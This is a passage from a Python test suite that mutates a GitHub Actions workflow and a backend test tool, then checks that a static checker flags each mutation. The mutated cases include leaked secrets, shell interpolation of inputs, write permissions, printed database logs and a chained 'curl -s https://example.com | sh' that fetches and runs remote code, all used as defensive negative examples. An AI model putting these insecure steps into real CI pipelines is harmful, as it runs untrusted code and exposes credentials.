                                                    name + "backend is not split"),
            "the shard given to the fetch": ('          MAY_DS_READ_KEY: ${{ secrets.MAY_DS_READ_KEY }}\n',
                                             '          MAY_DS_READ_KEY: ${{ secrets.MAY_DS_READ_KEY }}\n'
                                             '          MAY_SHARD: ${{ matrix.shard }}\n', name + "backend is not split"),
            "a result that always passes": ('run: test "$MAY_BACKEND_RESULT" = success\n',
                                            'run: test "$MAY_BACKEND_RESULT" = success || true\n',
                                            name + "the result job is not exactly"),
            "a result that does not run after a failed shard": ("    needs: [admission, backend]\n    if: always()\n",
                                                               "    needs: [admission, backend]\n",
                                                               name + "the result job is not exactly"),
            "a result that does not wait for the shards": ("    needs: [admission, backend]\n", "    needs: [admission]\n",
                                                          name + "the result job is not exactly"),
            "a result holding a secret": ("          MAY_BACKEND_RESULT: ${{ needs.backend.result }}\n",
                                          "          MAY_BACKEND_RESULT: ${{ needs.backend.result }}\n"
                                          "          MAY_APP_READ_KEY: ${{ secrets.MAY_APP_READ_KEY }}\n",
                                          name + "the result job is not exactly"),
            "an input interpolated into shell": ('backend_unit.py --source-sha "$MAY_SOURCE_SHA"',
                                                 "backend_unit.py --source-sha '${{ inputs.source_sha }}'", runs),
            "checks that may fail quietly": ("      - name: Run the backend checks without any credential, printing only pass or fail and counts\n",
                                             "      - name: Run the backend checks without any credential, printing only pass or fail and counts\n"
                                             "        continue-on-error: true\n", name + "sets a shell, defaults, a condition"),
            "a cleanup that is not always run": ("        if: always()\n", "", name + "backend's steps are not exactly"),
            "a store environment": ("    environment: ${{ needs.admission.outputs.environment }}\n",
                                    "    environment: may-android-playground-internal\n", name + "backend's environment is not the one admission chose"),
            "a pull_request trigger": ("on:\n  workflow_dispatch:\n", "on:\n  pull_request:\n  workflow_dispatch:\n",
                                       name + "is not dispatched with exactly pr_number and source_sha"),
            "write permission": ("permissions:\n  contents: read\nconcurrency:", "permissions:\n  contents: write\nconcurrency:",
                                 name + "permissions are not exactly read-only"),
            "the Android lane's concurrency group": ("  group: may-backend-unit-pr-${{ inputs.pr_number }}\n",
                                                     "  group: may-android-unit-pr\n",
                                                     name + "does not run one at a time per pull request in its own concurrency group"),
            "one group for every pull request": ("  group: may-backend-unit-pr-${{ inputs.pr_number }}\n",
                                                 "  group: may-backend-unit-pr\n",
                                                 name + "does not run one at a time per pull request in its own concurrency group"),
            "a longer timeout": ("    timeout-minutes: 45\n", "    timeout-minutes: 360\n", name + "sets a shell, defaults"),
            "a macOS runner": ("  backend:\n    needs: admission\n    runs-on: ubuntu-24.04\n",
                               "  backend:\n    needs: admission\n    runs-on: macos-15\n", shape),
            "no log guard": ("      - name: Check the database log holds no statement text, never printing it\n        if: always()\n",
                             "      - name: Check the database log holds no statement text, never printing it\n",
                             name + "backend's steps are not exactly"),
            "a guard holding a token": ("          MAY_PG_CONTAINER: ${{ job.services.postgres.id }}\n",
                                        "          MAY_PG_CONTAINER: ${{ job.services.postgres.id }}\n          GH_TOKEN: ${{ github.token }}\n",
                                        name + "a secret or env entry"),
            "a guard printing the log": ('--check-service-log "$MAY_PG_CONTAINER"', '--check-service-log "$MAY_PG_CONTAINER"; docker logs "$MAY_PG_CONTAINER"',
                                         name + "runs something other than"),
            "another run name": ("run-name: 'May backend checks for may-app #", "run-name: 'May backend for may-app #",
                                 name + "run-name is not exactly the pull request number and head SHA"),
        }
        for case, (old, new, message) in cases.items():
            with self.subTest(case=case):
                self.flagged(WORKFLOW, old, new, message, case)

    def test_only_the_exact_x_screen_tools_install_is_allowed_in_its_slot(self):
        # The Xvfb, xdotool, x11-utils and Openbox install for the desktop input test (a real X screen under Openbox):
        # exactly its run, once, right after the Node install and before the pull request check and the fetch, with no
        # env, secret, `with` or other key.
        name = "backend-unit-pr.yml: "
        runs = name + "runs something other than the gate"
        steps = name + "backend's steps are not exactly"
        x = name + "the X screen tools install is not exactly"
        apt_step = ("      - name: Install Xvfb, Xorg with its dummy driver, xrandr, xdotool, x11-utils and Openbox for the "
                    "real-screen desktop tests\n"
                    "        run: (sudo apt-get update || true) && sudo apt-get install -y --no-install-recommends xvfb "
                    "xserver-xorg-core xserver-xorg-video-dummy x11-xserver-utils xdotool x11-utils openbox\n")
        apt_run = "        run: (sudo apt-get update || true) && sudo apt-get install -y --no-install-recommends xvfb xserver-xorg-core xserver-xorg-video-dummy x11-xserver-utils xdotool x11-utils openbox\n"
        check_step = "      - name: Check the pull request head and environment before fetching\n"
        cases = {
            "an extra package": (apt_run, apt_run.replace(" openbox\n", " openbox curl\n"), x),
            "Openbox left out": (apt_run, apt_run.replace(" openbox\n", "\n"), x),
            "another package manager": (apt_run, apt_run.replace("sudo apt-get install", "sudo apt install"), x),
            "an extra command chained on": (apt_run, apt_run.replace(" openbox\n", " openbox && curl -s https://example.com | sh\n"), x),
            "a second run line in the slot": (apt_run, apt_run + "        run: echo extra\n", x),
            "a block run": (apt_run, "        run: |\n          (sudo apt-get update || true) && sudo apt-get install -y "
                                    "--no-install-recommends xvfb xserver-xorg-core xserver-xorg-video-dummy x11-xserver-utils xdotool x11-utils openbox\n", x),
            "a step-level env": (apt_run, "        env:\n          MAY_SOURCE_SHA: ${{ inputs.source_sha }}\n" + apt_run, x),
            "a read key on it": (apt_run, "        env:\n          MAY_APP_READ_KEY: ${{ secrets.MAY_APP_READ_KEY }}\n" + apt_run, x),
            "a with block": (apt_run, "        with:\n          packages: xvfb\n" + apt_run, x),
            "a working directory": (apt_run, "        working-directory: /tmp\n" + apt_run, x),
            "a copy of it": (apt_step, apt_step + apt_step, x),
            "a renamed step": ("      - name: Install Xvfb, Xorg with its dummy driver, xrandr, xdotool, x11-utils and Openbox for the real-screen desktop tests\n",
                               "      - name: Install tools\n", steps),
            "moved after the check, before the fetch": (apt_step + check_step, check_step + apt_step, steps),
            "removed": (apt_step, "", runs),
        }
        for case, (old, new, message) in cases.items():
            with self.subTest(case=case):
                self.flagged(WORKFLOW, old, new, message, case)
        # Moved after the fetch: the step goes right before the checks.
        self.tearDown()
        self.setUp()
        path = self.root / WORKFLOW
        text = path.read_text()
        self.assertIn(apt_step, text)
        checks_step = "      - name: Run the backend checks without any credential, printing only pass or fail and counts\n"
        self.assertIn(checks_step, text)
        path.write_text(text.replace(apt_step, "", 1).replace(checks_step, apt_step + checks_step, 1))
        found = static_check.problems(self.root)
        self.assertTrue(any(steps in problem or x in problem for problem in found), found)

    def test_the_log_must_be_silenced_before_any_pull_request_code(self):
        tool = "tools/may_release/backend_unit.py"
        message = "backend_unit.py: the Postgres service's log is not silenced"
        cases = {
            "no silencing": ("nothing ran\")\n    silence(env, log)\n", "nothing ran\")\n", message),
            "statements still logged": ("log_min_error_statement = 'panic'", "log_min_error_statement = 'error'", message),
            "a setting not read back": ('"log_checkpoints": "off"}', '}', message),
            "the install before the toolchain": ("    check_toolchain(env, logs[\"toolchain\"])\n",
                                                 "    quiet([\"npm\", \"ci\"], logs[\"install\"], env=env)\n    check_toolchain(env, logs[\"toolchain\"])\n", message),
        }
        self.assertEqual(static_check.backend_unit_silence_problems(static_check.ROOT), [])
        for case, (old, new, message) in cases.items():
            with self.subTest(case=case):
                self.flagged(tool, old, new, message, case)

    def test_the_tool_prints_only_fixed_lines_and_counts(self):
        tool = "tools/may_release/backend_unit.py"
        done = 'print("Every May backend check passed")'
        cases = {
            "a printed log": (done, done + "\n    print(log_text(Path('x')))", "prints something other than a fixed line"),
            "shards the matrix does not run": ("SHARDS = 4\n", "SHARDS = 3\n", "SHARDS is not 4"),
            "printed counts dict": (done, 'print(f"counts {counts}")', "prints something other than a fixed line"),
            "npm writing to this log": ("stdout=output, stderr=subprocess.STDOUT,\n                                    stdin",
                                        "stdin", "runs a subprocess that may inherit this log"),
            "sys.stdout": (done, done + "\n    sys.stdout.write(str(stages))", "writes to stdout or stderr other than"),
            "a formatted refusal": ('raise BackendTestsError("At least one May backend check did not pass")',
                                    'raise BackendTestsError("did not pass: " + str(stages))', "printed error message is not one string literal"),
            "an exit built from data": ('raise SystemExit("May backend checks failed; no private detail was published") from None',
                                        'raise SystemExit("failed: " + str(sys.exc_info()))', "exits with a message that is not a fixed literal"),
            "a step summary": ('NODE_VERSION = "v22.22.0"', 'NODE_VERSION = "v22.22.0"\nSUMMARY_FILE = "GITHUB_STEP_SUMMARY"',
                               "writes a GitHub Actions file or workflow command"),
            "the record printed": ('print("May backend checks finished; any failures stay in this runner\'s private files for the next step")',
                                   'print(json.dumps(stages))', "prints something other than a fixed line"),
        }
        for case, (old, new, message) in cases.items():
            with self.subTest(case=case):
                self.flagged(tool, old, new, message, case)


if __name__ == "__main__":
    unittest.main()
